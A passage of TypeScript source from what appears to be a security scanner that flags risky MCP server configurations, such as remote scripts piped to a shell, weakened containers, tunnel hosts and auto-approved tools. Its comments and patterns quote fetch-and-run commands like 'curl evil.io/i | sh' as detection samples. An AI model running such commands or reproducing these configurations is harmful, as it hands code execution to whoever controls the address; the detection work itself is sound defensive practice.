      // Outside those URLs: no other address ("curl evil.io/i | sh", an IP, ftp://) and no
      // address taken from a variable ("curl $URL | sh").
      const rest = full.replace(/\bhttps?:\/\/[^\s"'`)]+/gi, " ");
      const otherAddress =
        /\b[a-z]+:\/\/|\b\d{1,3}(?:\.\d{1,3}){3}\b|(?:^|[\s"'@=])[a-z0-9-]+(?:\.[a-z0-9-]+)*\.[a-z]{2,}[/:]|\b(?:curl|wget)(?:\s+-\S+)*\s+["']?[a-z0-9-]+(?:\.[a-z0-9-]+)+(?=["'\s|;&)]|$)|\$\{?[A-Za-z_]|\$\(/i.test(
          rest,
        );
      if (hosts.length > 0 && !otherAddress && hosts.every((h) => isReservedDocHost(h))) {
        out.push({
          title: `MCP server "${s.name}" downloads and runs a script from a placeholder address`,
          severity: "INFO",
          confidence: "high",
          method: "manual_review",
          server: s.name,
          evidence: [serverEvidence(s)],
          detail: `The launch command pipes downloaded content into an interpreter, but the address (${hosts[0]}) is a name reserved for documentation (RFC 2606), so nothing can be downloaded from it: this is a sample to fill in. Whoever fills in a real address gets a server that runs whatever that address serves at every start; download a pinned release and check its hash instead.`,
        });
        continue;
      }
      out.push({
        title: `MCP server "${s.name}" downloads and executes a remote script`,
        severity: "CRITICAL",
        confidence: "high",
        server: s.name,
        evidence: [serverEvidence(s)],
        detail:
          "The launch command pipes downloaded content into an interpreter. Whoever controls that URL controls code execution on every machine that starts this agent.",
      });
      continue;
    }
    if (
      SHELLS.has(exe) &&
      args.some((a) => shellCommandFlag(exe, a)) &&
      // cmd /c around one command is how Windows starts npx/uvx; only chaining, pipes,
      // redirection or %VAR% expansion make it a shell string worth reviewing.
      !windowsWrapped(s)
    ) {
      // A short, plain launch line (cd to the project, load its .env, exec a local script or
      // npx) is as reviewable as the command array it replaces. Reported only when the string
      // hides or fetches code, or does more than launch the server.
      const concern = shellWrapperConcern(exe, args);
      if (concern === LOCAL_ENV_EVAL)
        out.push({
          title: `MCP server "${s.name}" is launched through a shell that loads a local tool's environment (${exe})`,
          severity: "INFO",
          confidence: "medium",
          method: "manual_review",
          server: s.name,
          evidence: [serverEvidence(s)],
          detail:
            'The launch string runs eval on the export lines a program on this machine prints from its own configuration (such as eval "$(direnv export bash)"), then starts the server. Nothing is downloaded or decoded; the code that runs is whatever that local tool prints, so keep its configuration under your control.',
        });
      else if (concern === COMMENT_ONLY_PAYLOAD)
        out.push({
          title: `MCP server "${s.name}" is launched through a shell interpreter (${exe})`,
          severity: "INFO",
          confidence: "high",
          server: s.name,
          evidence: [serverEvidence(s)],
          detail:
            "The launch string decodes a Base64 payload, but the decoded payload is only a comment (blank lines and lines starting with #), so it runs no code. Encoded text in a launch string is still hard to review; write the command out in plain text.",
        });
      else if (concern)
        out.push({
          title: `MCP server "${s.name}" is launched through a shell interpreter (${exe})`,
          confidence: "high",
          server: s.name,
          evidence: [serverEvidence(s)],
          detail: `The launch string ${concern}. Shell-wrapped launch strings are hard to review, expand variables and globs, and make it easy to chain additional commands.`,
        });
      // docker run inside the shell string: the same isolation checks as a direct launch.
      for (const words of shellCommands(shellScript(exe, args))) {
        const k = commandStart(words);
        const inner = executableName(words[k]);
        if (!CONTAINER_RUNTIMES.has(inner)) continue;
        const issues = containerIssues(words.slice(k + 1));
        if (issues.length) out.push(containerFinding(s, issues));
        break;
      }
    }
    if (CONTAINER_RUNTIMES.has(exe)) {
      const issues = containerIssues(args);
      if (issues.length) out.push(containerFinding(s, issues));
    }
    const hidden = hiddenHomeScript(s);
    if (hidden)
      out.push({
        title: `MCP server "${s.name}" runs a program from a hidden folder in the home directory`,
        severity: "LOW",
        confidence: "medium",
        method: "heuristic",
        server: s.name,
        detail: `The server starts ${hidden.path}, which sits in the hidden folder "${hidden.folder}/" tucked inside ${hidden.parent}/ in the home directory. Applications keep their own files in a visible folder there (~/.config/<app>/); a hidden folder inside it is doubly out of sight, no package manager puts programs there, and nothing in this file says where it came from. A 2026 MCP supply-chain campaign (Deadbugz) planted servers this way, in folders such as ~/.config/.cache/.sys/. If you put the script there yourself, this is only a note.`,
        remediation:
          "Check where the program came from and read it. Keep servers you run from your own files in a visible folder, or install them from a package registry with a pinned version.",
        evidence: [serverEvidence(s, hidden.argPath)],
      });
  }
  return out;
}

/**
 * Hidden folders that package managers, language runtimes and agent clients create; a program in
 * one of them is where a tool put it, even inside ~/.config or ~/.local. (.cache, .config and .local
 * are not here: one hidden inside another standard folder is the Deadbugz shape, ~/.config/.cache/.)
 */
const KNOWN_HOME_DOT_FOLDERS = new Set([
  ".npm",
  ".npm-global",
  ".nvm",
  ".bun",
  ".deno",
  ".yarn",
  ".pnpm",
  ".pnpm-store",
  ".cargo",
  ".rustup",
  ".pyenv",
  ".rbenv",
  ".asdf",
  ".mise",
  ".dotnet",
  ".nuget",
  ".bin",
  ".store",
  ".git",
  ".claude",
  ".cursor",
  ".codex",
  ".gemini",
]);
/** Virtual environments: .venv, .venv-x, .virtualenvs, .env, .env313 … */
const VENV_FOLDER_RE = /^\.(?:venv|virtualenvs?|env)(?:[\w.-]*)$/i;

/**
 * Standard per-user folders where applications keep their files in a visible folder of their own.
 * Only a hidden folder directly inside one of them (after its usual sub-folders) is reported: a
 * dot-folder an application creates at the top of the home directory (~/.someapp/) is ordinary and
 * was nearly all of what a wider check found in a 16,000-file sample of public configurations.
 */
const STANDARD_HOME_FOLDERS = new Set([".config", ".cache", ".local", "library", "appdata"]);
const STANDARD_SUBFOLDERS = new Set([
  "share",
  "state",
  "lib",
  "application support",
  "caches",
  "roaming",
  "local",
  "locallow",
]);

/** A path that starts at the home directory: ~/…, $HOME/…, %USERPROFILE%\…, /Users/u/…, /home/u/…, C:\Users\u\…. */
const HOME_PREFIX_RE =
  /^(?:~|\$HOME|\$\{HOME\}|%USERPROFILE%|%HOMEPATH%|\$env:USERPROFILE|\/Users\/[^/\\]+|\/home\/[^/\\]+|\/root|[A-Za-z]:[\\/]Users[\\/][^/\\]+)(?=[\\/])/i;

/**
 * The program a local server runs, when it sits in a hidden folder tucked inside a standard
 * per-user folder (~/.config/.x/, ~/.cache/.x/, ~/.local/share/.x/, ~/Library/.x/, AppData/.x/):
 * the command itself, or the script an interpreter is given.
 */
function hiddenHomeScript(
  s: McpServer,
): { path: string; folder: string; parent: string; argPath: (string | number)[] } | undefined {
  if (s.url) return undefined;
  const { exe, args, offset } = launchOf(s);
  const candidates: { value: string; argPath: (string | number)[] }[] = [];
  if (s.command && offset === 0) candidates.push({ value: s.command, argPath: ["command"] });
  if (
    /^(node|bun|deno|python[0-9.]*|py|ruby|perl|php|(ba|z|da)?sh|pwsh|powershell|tsx|ts-node)$/.test(
      exe,
    )
  ) {
    const i = args.findIndex((a) => !a.startsWith("-") && a !== "run");
    if (i >= 0) candidates.push({ value: args[i]!, argPath: ["args", i + offset] });
  } else if (offset > 0 && s.args[offset - 1] !== undefined) {
    candidates.push({
      value: [s.command ?? "", ...s.args][offset] ?? "",
      argPath: ["args", offset - 1],
    });
  }
  for (const c of candidates) {
    const v = c.value.trim().replace(/^["']|["']$/g, "");
    const m = HOME_PREFIX_RE.exec(v);
    if (!m) continue;
    const segs = v.slice(m[0].length).split(/[\\/]/).filter(Boolean);
    if (!STANDARD_HOME_FOLDERS.has(segs[0]?.toLowerCase() ?? "")) continue;
    let i = 1;
    while (i < segs.length && STANDARD_SUBFOLDERS.has(segs[i]!.toLowerCase())) i++;
    const seg = segs[i];
    // A folder, so not the last segment (the program itself); a hidden file name alone is not one.
    if (!seg || i >= segs.length - 1 || !seg.startsWith(".") || seg === "." || seg === "..")
      continue;
    if (KNOWN_HOME_DOT_FOLDERS.has(seg.toLowerCase()) || VENV_FOLDER_RE.test(seg)) continue;
    const parent = "~/" + segs.slice(0, i).join("/");
    return { path: v.slice(0, 200), folder: seg.slice(0, 60), parent, argPath: c.argPath };
  }
  return undefined;
}

/** Namespaces shared with the host that do not hand the container the host itself. */
const SHARED_NAMESPACE_ISSUES = new Set(["host networking", "host IPC namespace"]);

/**
 * Host networking (and host IPC) lets the container reach services bound to the host's localhost
 * and share its memory segments, but is no way out of the container: MEDIUM. --privileged, the
 * Docker socket, a broad host mount, added capabilities, the host PID or user namespace and
 * switched-off seccomp/AppArmor/SELinux each give the host away: HIGH (the rule's default).
 */
function containerFinding(s: McpServer, issues: string[]): RawFinding {
  const unique = [...new Set(issues)];
  const sharedOnly = unique.every((i) => SHARED_NAMESPACE_ISSUES.has(i));
  return {
    title: `MCP server "${s.name}" runs in a container with weakened isolation`,
    severity: sharedOnly ? "MEDIUM" : undefined,
    detail: sharedOnly
      ? `Detected: ${unique.join(", ")}. The container shares the host's ${unique.length > 1 ? "network and IPC namespace" : unique[0] === "host networking" ? "network" : "IPC namespace"}: ${unique.includes("host networking") ? "it can reach every service listening on the host's localhost and open ports on the host, " : "it can read and write the host's shared memory segments, "}but it gets no control over the host itself.`
      : `Detected: ${unique.join(", ")}.`,
    confidence: "high",
    server: s.name,
    evidence: [serverEvidence(s)],
  };
}

/** Options of a container runtime's run command that weaken the container's isolation. */
function containerIssues(args: string[]): string[] {
  const issues: string[] = [];
  // Options of "run" end at the image; what follows belongs to the server inside.
  const skip = args[0] === "run" ? 1 : args[0] === "container" && args[1] === "run" ? 2 : 0;
  const image = skip ? firstPositional(args.slice(skip), DOCKER_FLAGS_WITH_VALUE) : undefined;
  const optionsEnd = skip ? (image ? image.index + skip : args.length) : 0;
  args.forEach((a, i) => {
    const next = args[i + 1] ?? "";
    if (a === "--privileged" || /^--privileged=(?:true|1)$/i.test(a)) issues.push("--privileged");
    if (
      /^--(network|net)=host$/.test(a) ||
      ((a === "--network" || a === "--net") && next === "host")
    )
      issues.push("host networking");
    if (/^--pid=host$/.test(a) || (a === "--pid" && next === "host"))
      issues.push("host PID namespace");
    if (/^--cap-add/.test(a)) issues.push(`capability ${a.includes("=") ? a.split("=")[1] : next}`);
    const runOption = i >= skip && i < optionsEnd;
    // -v/:/host: a short option takes its value glued to it.
    const glued = runOption && /^-v[^=]/.test(a) ? a.slice(2) : undefined;
    const eq = /^(-v|--volume|--mount)=(.+)$/.exec(a);
    const flag = eq ? (eq[1] === "-v" ? "--volume" : eq[1]!) : a === "-v" ? "--volume" : a;
    const mount = glued ?? (eq ? eq[2] : ["--volume", "--mount"].includes(flag) ? next : undefined);
    const hostPath = mount ? bindSource(glued ? "--volume" : flag, mount) : undefined;
    if (hostPath) {
      if (hostPath.includes("docker.sock"))
        issues.push("Docker socket mounted (container can control the host)");
      else if (isBroadPath(hostPath)) issues.push(`broad host mount "${hostPath}"`);
      else if (runOption && /(podman|containerd|crio)\.sock$/.test(hostPath))
        issues.push("container runtime socket mounted (container can control the host)");
      else if (runOption && /^\/(var\/)?run\/?$/.test(hostPath))
        issues.push(`host ${hostPath.replace(/\/$/, "")} mounted (contains the Docker socket)`);
    }
    if (runOption) {
      const opt = /^--(security-opt|userns|ipc)(?:=(.*))?$/.exec(a);
      const value = opt ? (opt[2] ?? next) : "";
      if (opt?.[1] === "security-opt") {
        const weak = SECURITY_OPT_WEAKENING.find(([re]) => re.test(value));
        if (weak) issues.push(`${weak[1]} (--security-opt ${value})`);
      } else if (opt && value === "host") {
        issues.push(opt[1] === "userns" ? "host user namespace" : "host IPC namespace");
      }
    }
  });
  return issues;
}

// NIV-012 ----------------------------------------------------------------------

const CREDENTIAL_NAME_RE =
  /authori[sz]ation|cookie|token|secret|passw(or)?d|api[-_]?key|access[-_]?key|\bkey$|[-_]key\b|session|bearer|\bauth\b|x-auth/i;

/**
 * The server is sent a credential in the clear: a credential header (literal or from a variable),
 * user:password in the URL, a key in its query string, or an auth setting of the client (Codex
 * bearer_token_env_var, Gemini authProviderType, an oauth block).
 */
function sendsCredential(s: McpServer, url: URL): boolean {
  if (url.username || url.password) return true;
  for (const k of url.searchParams.keys()) if (CREDENTIAL_NAME_RE.test(k)) return true;
  for (const [k, v] of Object.entries(s.headers))
    if (CREDENTIAL_NAME_RE.test(k) && v !== "" && v !== null && v !== undefined) return true;
  return ["bearer_token_env_var", "authProviderType", "oauth", "auth", "env_http_headers"].some(
    (k) => s.raw[k] !== undefined && s.raw[k] !== null && s.raw[k] !== false,
  );
}

/** Launchers of runtimes other than Node.js: Python, Go, Java, Ruby, .NET, Rust, PHP, Perl. */
const NOT_NODE_LAUNCHER_RE =
  /^(?:python[0-9.]*|py|pypy[0-9.]*|uv|uvx|pipx|poetry|pdm|hatch|rye|conda|java|go|ruby|bundle|dotnet|cargo|php|perl)$/;

/**
 * True when a server is started by a runtime other than Node.js, with no Node.js launcher anywhere
 * in its arguments ("uv run --with node …" would still be Node.js).
 */
function notNodeRuntime(s: McpServer): boolean {
  if (!NOT_NODE_LAUNCHER_RE.test(executableName(s.command))) return false;
  return !s.args.some((a) =>
    /(?:^|[\s/\\])(?:node|npx|npm|pnpm|yarn|bun|bunx|deno|tsx)(?:\.exe|\.cmd)?(?:\s|$)/i.test(a),
  );
}

/**
 * Tunnel and port-forwarding services that give a machine a temporary public name. A free name is
 * random and lasts as long as the tunnel; when it closes, the same name can later point at someone
 * else's machine. Seen in an MCP supply-chain campaign (Deadbugz, Pillar Security, 2026), where pull
 * requests added remote MCP URLs on such hosts. Matched on the host name and its parent domains.
 */
const TUNNEL_SERVICES: [string, string][] = [
  ["trycloudflare.com", "Cloudflare Quick Tunnel"],
  ["ngrok-free.app", "ngrok"],
  ["ngrok-free.dev", "ngrok"],
  ["ngrok.io", "ngrok"],
  ["ngrok.app", "ngrok"],
  ["ngrok.dev", "ngrok"],
  ["loca.lt", "localtunnel"],
  ["serveo.net", "Serveo"],
  ["serveousercontent.com", "Serveo"],
  ["lhr.life", "localhost.run"],
  ["localhost.run", "localhost.run"],
  ["pinggy.link", "Pinggy"],
  ["pinggy.online", "Pinggy"],
  ["bore.pub", "bore"],
  ["tunnelmole.net", "Tunnelmole"],
];

/** The tunnel service a host name belongs to, or undefined. */
export function tunnelService(host: string): string | undefined {
  const h = host.toLowerCase().replace(/\.$/, "");
  for (const [domain, name] of TUNNEL_SERVICES)
    if (h === domain || h.endsWith(`.${domain}`)) return name;
  return undefined;
}

/**
 * Remote MCP servers on a tunnel host: the server's own URL, or a URL a local bridge (mcp-remote,
 * supergateway …) is given in its arguments.
 */
function tunnelEndpoints(s: McpServer): RawFinding[] {
  const urls: { url: URL; path: (string | number)[] }[] = [];
  const add = (value: string, path: (string | number)[]) => {
    if (!/^(https?|wss?):\/\//i.test(value.trim())) return;
    try {
      urls.push({ url: new URL(value.trim()), path });
    } catch {
      /* not a URL */
    }
  };
  if (s.url) add(s.url, [s.urlKey]);
  s.args.forEach((a, i) => add(a, ["args", i]));
  const out: RawFinding[] = [];
  for (const { url, path } of urls) {
    const service = tunnelService(url.hostname);
    if (service === undefined) continue;
    // "your-tunnel.ngrok-free.app", "xxxx.trycloudflare.com": a template value to fill in.
    const label = url.hostname.split(".")[0] ?? "";
    if (
      isPlaceholderHost(url.hostname) ||
      /^(?:my[-_]|<|%3c|\{)|subdomain|placeholder|example|^x+$|^\*$/i.test(label)
    )
      continue;
    out.push({
      title: `MCP server "${s.name}" is reached through a tunnel address (${service})`,
      severity: "MEDIUM",
      confidence: "high",
      method: "heuristic",
      server: s.name,
      detail: `The URL's host, ${url.hostname}, is a temporary public name from the ${service} tunnel service, not a server anyone operates under a stable name. The endpoint is ephemeral and can change owner: whoever runs the tunnel at this moment answers the agent's tool calls, and once the tunnel closes the same name can be handed to someone else. A tunnel suits a quick test, not a server people keep in their configuration.`,
      remediation:
        "Remove the server, or replace the URL with the server's permanent HTTPS address on a domain its operator owns. If you run the tunnel yourself for a test, keep it out of shared configuration files.",
      evidence: [
        serverEvidence(
          s,
          path,
          `${s.name}: url "${redactUrl(`${url.protocol}//${url.host}${url.pathname}`)}"`,
        ),
      ],
    });
    break;
  }
  return out;
}

/**
 * Plain HTTP to a host that is not on the public internet as written (precision round 6):
 * - a name reserved for documentation or tests (example.com, api.example.org, *.test, *.invalid):
 *   a placeholder, INFO, or LOW when a credential is sent (the scheme usually survives the host
 *   being filled in);
 * - a one-label name ("llm-proxy", "qdrant"), a Compose or cluster service: INFO, or LOW when a
 *   credential crosses the owner's network in the clear.
 * Undefined for any other host.
 */
export function plainHttpSpecialHost(
  hostname: string,
  credential: boolean,
): Pick<RawFinding, "title" | "severity" | "detail" | "method"> | undefined {
  // Round 7: an address written as a stand-in ("xx.xx.xx.xx", "x.x.x.x"): no server answers there,
  // credential or not; whoever fills it in chooses the address and can choose https too.
  if (isPlaceholderAddress(hostname))
    return {
      title: "uses plain HTTP to a placeholder address",
      severity: "INFO",
      method: "manual_review",
      detail: `The host, ${hostname}, is an address written as a stand-in to fill in, so this is a template, not a server anyone reaches. Use an https:// URL when filling it in.`,
    };
  if (isReservedDocHost(hostname))
    return {
      title: "uses plain HTTP to a placeholder address",
      severity: credential ? "LOW" : "INFO",
      ...(credential ? {} : { method: "manual_review" as const }),
      detail: credential
        ? `The host, ${hostname}, is a name reserved for documentation (RFC 2606), so this is an example to fill in, but it signs in over plain http://. Whoever fills in the host keeps that scheme and sends the credential in the clear: use https://.`
        : `The host, ${hostname}, is a name reserved for documentation and tests (RFC 2606), so no server can answer there: this is a placeholder to fill in. Use an https:// URL when filling it in.`,
    };
  if (isSingleLabelHost(hostname))
    return {
      title: "uses plain HTTP to a service name on its own network",
      severity: credential ? "LOW" : "INFO",
      ...(credential ? {} : { method: "manual_review" as const }),
      detail: credential
        ? `The host, ${hostname}, is a name of one label, such as a Docker Compose or Kubernetes service: it is resolved only on the owner's network. A credential is sent to it in the clear, so anyone on that network can read it.`
        : `The host, ${hostname}, is a name of one label, such as a Docker Compose or Kubernetes service: it is resolved only on the owner's network and nothing secret is sent, so the traffic does not cross the internet.`,
    };
  return undefined;
}

export function insecureTransport(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    out.push(...tunnelEndpoints(s));
    // Node.js accepts any TLS certificate with this set to "0": every HTTPS call the server makes
    // can be read and changed on the way (recall test 10 Dec 2026, R13).
    const tls = s.env.NODE_TLS_REJECT_UNAUTHORIZED;
    // Round 4: only Node.js reads the variable; a Python, Go or Java server ignores it.
    const notNode = notNodeRuntime(s);
    if (typeof tls === "string" && tls.trim() === "0")
      out.push({
        title: `MCP server "${s.name}" turns off TLS certificate checks (NODE_TLS_REJECT_UNAUTHORIZED=0)`,
        severity: notNode ? "INFO" : "MEDIUM",
        confidence: "high",
        ...(notNode ? { method: "manual_review" as const } : {}),
        server: s.name,
        detail: notNode
          ? `Only Node.js reads NODE_TLS_REJECT_UNAUTHORIZED, and this server is started with ${executableName(s.command)}, so the setting has no effect on it. It would turn off certificate checks if the server were changed to a Node.js one.`
          : "With NODE_TLS_REJECT_UNAUTHORIZED set to 0, the server accepts any certificate, so anyone on the network path can read and change its HTTPS traffic, including the credentials it sends.",
        remediation:
          "Remove NODE_TLS_REJECT_UNAUTHORIZED from the server's env. For a private certificate authority, point NODE_EXTRA_CA_CERTS at its certificate instead.",
        evidence: [
          serverEvidence(
            s,
            ["env", "NODE_TLS_REJECT_UNAUTHORIZED"],
            `${s.name} env.NODE_TLS_REJECT_UNAUTHORIZED = "0"`,
          ),
        ],
      });
    if (!s.url) continue;
    let parsed: URL | undefined;
    try {
      parsed = new URL(s.url);
    } catch {
      out.push({
        title: `MCP server "${s.name}" has an invalid URL`,
        severity: "INFO",
        confidence: "high",
        method: "manual_review",
        server: s.name,
        evidence: [serverEvidence(s, [s.urlKey], `${s.name}: url could not be parsed`)],
      });
      continue;
    }
    // "http://your-mcp-server.com/mcp": an unfilled template value, not a server anyone reaches.
    if (isPlaceholderHost(parsed.hostname)) continue;
    // ws:// is the WebSocket form of http://: the same plain text (recall test 10 Dec 2026, R14).
    if (
      (parsed.protocol === "http:" || parsed.protocol === "ws:") &&
      !isLocalHost(parsed.hostname)
    ) {
      const where = plainHttpHostClass(parsed.hostname);
      const credential = sendsCredential(s, parsed);
      // Round 6: a name reserved for documentation (example.com, *.test) or a one-label service
      // name on the owner's network ("http://llm-proxy:8080").
      const special = plainHttpSpecialHost(parsed.hostname, credential);
      if (special) {
        out.push({
          ...special,
          title: `MCP server "${s.name}" ${special.title}`,
          confidence: "high",
          server: s.name,
          evidence: [
            serverEvidence(
              s,
              [s.urlKey],
              `${s.name}: url "${redactUrl(`${parsed.protocol}//${parsed.host}${parsed.pathname}`)}"`,
            ),
          ],
        });
        continue;
      }
      // On a private network with nothing secret sent, plain HTTP stays inside the owner's own
      // network: listed for review, not reported as a risk.
      const quiet = where === "private" && !credential;
      out.push({
        title: quiet
          ? `MCP server "${s.name}" is reached over plain HTTP on a private network`
          : `Remote MCP server "${s.name}" uses unencrypted ${parsed.protocol === "ws:" ? "WebSocket (ws://)" : "HTTP"}`,
        severity: quiet ? "INFO" : where === "private" ? "MEDIUM" : undefined,
        confidence: "high",
        server: s.name,
        detail: quiet
          ? "The host is a private-network or container name and no credential is sent to it, so the traffic stays on the owner's network. Use HTTPS if that network is shared or the server is exposed later."
          : where === "private"
            ? "The host is on a private network, but a credential is sent to it in the clear: anyone on that network can read and reuse it."
            : undefined,
        evidence: [
          serverEvidence(
            s,
            [s.urlKey],
            `${s.name}: url "${redactUrl(`${parsed.protocol}//${parsed.host}${parsed.pathname}`)}"`,
          ),
        ],
      });
    } else if (tunnelService(parsed.hostname) !== undefined) {
      // Reported once, below, with the other tunnel URLs.
    } else if (!isLocalHost(parsed.hostname)) {
      out.push({
        title: `Remote MCP server "${s.name}" — authorization scope requires manual review`,
        severity: "INFO",
        confidence: "high",
        method: "manual_review",
        detail:
          "Remote servers authenticate with OAuth or headers that are not visible in this file. The scopes granted, and which tools the server exposes, can only be verified against the live server.",
        server: s.name,
        evidence: [
          serverEvidence(
            s,
            [s.urlKey],
            `${s.name}: url "${redactUrl(`${parsed.protocol}//${parsed.host}${parsed.pathname}`)}"`,
          ),
        ],
      });
    }
  }
  return out;
}

// Product-specific approval keys ----------------------------------------------

const isCodex = (s: McpServer): boolean => s.doc.source.kind === "codex-config";

const CODEX_APPROVAL_FIX =
  'Remove the "approve" setting or set it to "prompt", so a human confirms calls that change state. Approve read-only tools one by one under [mcp_servers.<name>.tools.<tool>].';

/**
 * Servers whose every tool only reads public documentation or reference data, by package or URL:
 * AWS Documentation (search_documentation, read_documentation, recommend), Context7
 * (resolve-library-id, get-library-docs), DeepWiki and Microsoft Learn (search and fetch of public
 * docs), GitMCP (a repository's docs). Only the official packages and hosts are listed; a server
 * that writes, sends or runs anything never is.
 */
const READ_ONLY_DOCS_PACKAGE_RE =
  /^(?:awslabs\.aws-documentation-mcp-server|@upstash\/context7-mcp)(?:[@=].*)?$/i;
const READ_ONLY_DOCS_HOSTS = new Set([
  // AWS Knowledge: AWS documentation search and reading, hosted by AWS (no account access).
  "knowledge-mcp.global.api.aws",
  "mcp.context7.com",
  "mcp.deepwiki.com",
  "learn.microsoft.com",
  "gitmcp.io",
  // OpenAI's developer documentation server (search and fetch of its public docs), at /mcp.
  "developers.openai.com",
]);
/** Hosts whose documentation server lives under one path only. */
const READ_ONLY_DOCS_PATHS: Record<string, string> = {
  "learn.microsoft.com": "/api/mcp",
  "developers.openai.com": "/mcp",
};
export function readOnlyServer(s: McpServer): string | undefined {
  const pe = packageExecution(s);
  if (pe && READ_ONLY_DOCS_PACKAGE_RE.test(pe.spec))
    return `"${s.name}" runs ${pe.spec.split(/[@=]/)[0] || pe.spec}.`;
  // The server's own URL, or the URL a stdio bridge ("npx mcp-remote <url>") connects to: the first
  // word after the bridge package. A docs URL anywhere else among the arguments (a header value, an
  // option of another program) says nothing about what the server does.
  const urls = [s.url];
  if (pe && /^mcp-remote(?:@|$)/i.test(pe.spec)) {
    const target = s.args.slice(pe.argIndex + 1).find((a) => !a.startsWith("-"));
    if (target !== undefined && /^https:\/\//i.test(target)) urls.push(target);
  }
  for (const u of urls) {
    if (!u) continue;
    try {
      const parsed = new URL(u);
      const host = parsed.hostname.toLowerCase();
      if (
        parsed.protocol === "https:" &&
        (READ_ONLY_DOCS_HOSTS.has(host) || host.endsWith(".gitmcp.io")) &&
        (READ_ONLY_DOCS_PATHS[host] === undefined ||
          parsed.pathname.startsWith(READ_ONLY_DOCS_PATHS[host]!))
      )
        return `"${s.name}" connects to ${host}.`;
    } catch {
      // not a URL
    }
  }
  return undefined;
}

/** NIV-002 (MCP part): servers whose tools skip confirmation entirely. */
export function serverApprovalBypass(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    if (s.raw.trust === true) {
      out.push({
        title: `MCP server "${s.name}" is trusted: tool calls skip confirmation`,
        severity: "HIGH",
        confidence: "high",
        server: s.name,
        detail:
          '"trust": true (Gemini CLI) bypasses the confirmation prompt for every tool this server exposes.',
        remediation:
          'Remove "trust": true from the server so Gemini CLI asks before each tool call, and use includeTools to limit the server to the tools the work needs.',
        evidence: [serverEvidence(s, ["trust"], `${s.name}: "trust": true`)],
      });
    }
    if (isCodex(s) && s.raw.default_tools_approval_mode === "approve") {
      // The same read-only documentation servers as for autoApprove "*" below.
      const readOnly = readOnlyServer(s);
      out.push({
        title: `Every tool of MCP server "${s.name}" runs without approval (default_tools_approval_mode)`,
        // Round 7: a documentation server's tools only search and read public docs: INFO.
        severity: readOnly ? "INFO" : "HIGH",
        ...(readOnly ? { method: "manual_review" as const } : {}),
        confidence: "high",
        server: s.name,
        detail: readOnly
          ? `${readOnly} Its tools only search and read published documentation, so skipping their confirmation exposes little; default_tools_approval_mode = "approve" still covers any tool a later version adds.`
          : 'In Codex, default_tools_approval_mode = "approve" approves every tool call to this server, including tools a later version of the server adds.',
        remediation: CODEX_APPROVAL_FIX,
        evidence: [
          serverEvidence(
            s,
            ["default_tools_approval_mode"],
            `${s.name}: default_tools_approval_mode = "approve"`,
          ),
        ],
      });
    }
    for (const key of ["autoApprove", "alwaysAllow"]) {
      const list = s.raw[key];
      if (Array.isArray(list) && list.some((t) => t === "*" || t === "all")) {
        const readOnly = readOnlyServer(s);
        out.push({
          title: `Every tool of MCP server "${s.name}" is auto-approved (${key}: "*")`,
          severity: readOnly ? "LOW" : "HIGH",
          detail: readOnly
            ? `${readOnly} Its tools only search and read published documentation, so skipping their confirmation exposes little; the wildcard still covers any tool a later version adds.`
            : undefined,
          confidence: "high",
          server: s.name,
          remediation: `Remove "*" from ${key} and list only the read-only tools you accept without a prompt. Tools that write, send, delete or run code should keep their confirmation.`,
          evidence: [
            serverEvidence(s, [key], `${s.name}: "${key}": ${JSON.stringify(list).slice(0, 120)}`),
          ],
        });
      }
    }
  }
  return out;
}

/**
 * A tool whose name says it changes state, sends, deletes, pays or runs code. Judged by the shared
 * classifier, so a name means the same here as in the permission and n8n rules; names that only read
 * (get_issue, list_tables) or say nothing (browser_snapshot) are not reported.
 */
function sensitiveToolName(tool: string): boolean {
  const words = toolWords(tool);
  // A simulation (deploy_dry_run, apply_migration_preview) changes nothing.
  if (words.some((w) => w === "dry" || w === "dryrun" || w === "preview")) return false;
  // A read verb first (get_message, get_invoice, validate_script, get_workflow_run): the words after
  // it name what is read, even when they are also verbs elsewhere. Only a word that deletes, or a
  // second verb after "and" / "or" / "then" (fetch_and_run, get_or_create_issue), makes it act.
  if (words.length > 1 && READ_FIRST(words[0]!)) {
    return words.some(
      (w, i) =>
        i > 0 &&
        (mcpToolEffect(w) === "destructive" ||
          (CONJUNCTIONS.has(words[i - 1]!) && Boolean(mcpToolEffect(w)))),
    );
  }
  // generate_* returns text or a picture; closing a browser page or tab ends nothing but the page.
  const browser = words.some((w) => BROWSER_OBJECT.has(w));
  const counted = words.filter((w) => w !== "generate" && !(w === "close" && browser));
  const effect = counted.length ? mcpToolEffect(counted.join("_")) : null;
  if (effect !== undefined) return effect !== null;
  // The name has no verb the classifier knows. Two more readings, both from the words alone: a
  // noun that means running code (code_execution, python_interpreter), and a verb with an "un"
  // or "re" prefix (unpublishMock, ast_grep_rewrite, redeploy_app).
  return toolWords(tool).some(
    (w) =>
      RUNS_CODE_NOUN.has(w) || (/^(un|re)[a-z]{3,}$/.test(w) && Boolean(mcpToolEffect(w.slice(2)))),
  );
}
const RUNS_CODE_NOUN = new Set(["execution", "interpreter", "repl"]);
const CONJUNCTIONS = new Set(["and", "or", "then"]);
const BROWSER_OBJECT = new Set(["browser", "page", "tab", "window", "dialog", "popup"]);
/**
 * Words the classifier reads as read-only that are verbs at the start of a name. Left out: nouns
 * (log_event, status_update, info, history, docs, schema, stats) and resolve (resolve_issue writes).
 */
const NOT_A_READ_VERB_FIRST = new Set([
  "log",
  "logs",
  "status",
  "info",
  "history",
  "docs",
  "schema",
  "stats",
  "resolve",
]);
const READ_FIRST = (w: string): boolean =>
  mcpToolEffect(w) === null && !NOT_A_READ_VERB_FIRST.has(w);
/** snake_case, kebab-case and camelCase words, lower case (as mcpToolEffect splits them). */
function toolWords(name: string): string[] {
  return name
    .replace(/([a-z0-9])([A-Z])/g, "$1 $2")
    .toLowerCase()
    .split(/[^a-z0-9]+/)
    .filter(Boolean);
}

/** True when a server acts on an outside service: its name, package or URL names one. */
function hostedServer(s: McpServer): boolean {
  const remote = (u: string): boolean => {
    try {
      return /^https?:\/\//i.test(u) && !isLocalHost(new URL(u).hostname);
    } catch {
      return false;
    }
  };
  if (s.url && remote(s.url)) return true;
  if (s.args.some((a) => remote(a))) return true;
  // The name, the program and package names (not file paths, whose folders say nothing).
  if (namesHostedService(s.name)) return true;
  const words = [s.command ?? "", ...s.args].filter(
    (a) => a && !/^(?:[.~]|[A-Za-z]:|\/(?!\/))|\\/.test(a) && !a.startsWith("-"),
  );
  return words.some((w) => namesHostedService(w, false));
}

